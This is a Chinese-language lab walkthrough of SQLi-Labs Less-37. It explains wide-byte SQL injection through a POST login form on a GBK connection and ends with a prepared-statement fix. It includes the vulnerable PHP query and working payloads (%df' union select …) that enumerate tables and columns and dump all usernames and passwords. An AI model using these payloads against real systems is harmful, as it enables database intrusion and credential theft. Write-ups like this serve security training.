# SQLi-Labs Less-37 宽字节注入（POST） 通关笔记

> L37 = L34 的 mysqli 版。
>
> **POST + 宽字节 + 2 列。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-37 (MySQL_real_escape_string - POST) |
| 地址 | `http://localhost/sqli-labs/Less-37/` |
| 传参 | POST（`uname` / `passwd`） |
| 防护 | `mysqli_real_escape_string` + GBK |
| 查询列数 | **2 列** |

---

## 二、后台代码

```php
$uname  = mysqli_real_escape_string($con1, $_POST['uname']);
$passwd = mysqli_real_escape_string($con1, $_POST['passwd']);
mysqli_query($con1, "SET NAMES gbk");

$sql = "SELECT username, password FROM users
        WHERE username='$uname' and password='$passwd' LIMIT 0,1";
```

**注意：`SELECT username, password` → 2 列。**

---

## 三、我的解题步骤

### 步骤 1：宽字节 union（2 列）

```
uname=-1%df' union select 1,0x41424344 -- 
passwd=x
```

**实测：**

```
Your Login name:1
Your Password:ABCD
```

### 步骤 2：爆库

```
uname=-1%df' union select database(),version() -- 
passwd=x
```

**返回：**

```
security | 5.7.26
```

### 步骤 3：爆表

```
uname=-1%df' union select 1,group_concat(table_name)
from information_schema.tables where table_schema=database() -- 
passwd=x
```

### 步骤 4：爆字段

```
uname=-1%df' union select 1,group_concat(column_name)
from information_schema.columns where table_name=0x7573657273 -- 
passwd=x
```

### 步骤 5：爆数据

```
uname=-1%df' union select 1,group_concat(username,0x3a,password) from users -- 
passwd=x
```

---

## 四、原理分析

### 4.1 和 L34 的区别

| | L34 | **L37** |
| --- | --- | --- |
| 转义 | `addslashes` | `mysqli_real_escape_string` |
| 字符集 | GBK | GBK |
| 列数 | 2 | 2 |
| payload | 一样 | 一样 |

### 4.2 为什么 2 列

**登录功能只查 `username` 和 `password`。**

**union 必须凑够 2 列。**

---

## 五、踩坑

### 坑 1：用 3 列

**报列数不匹配。**

### 坑 2：`%df` 没发出去

**POST body 里要写 `%df`（URL 编码），或发原始字节 0xDF。**

### 坑 3：引号被转义

**爆字段用十六进制。**

---

## 六、防御

```php
$link->set_charset('utf8mb4');
$stmt = $mysqli->prepare("SELECT username, password FROM users
                          WHERE username=? AND password=? LIMIT 0,1");
$stmt->bind_param('ss', $uname, $passwd);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 传参 | POST |
| 列数 | 2 |
| payload | `uname=-1%df' union select 1,2 -- ` |

**一句话**：

> **L37 是 L34 换了转义函数——宽字节的套路完全一样。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
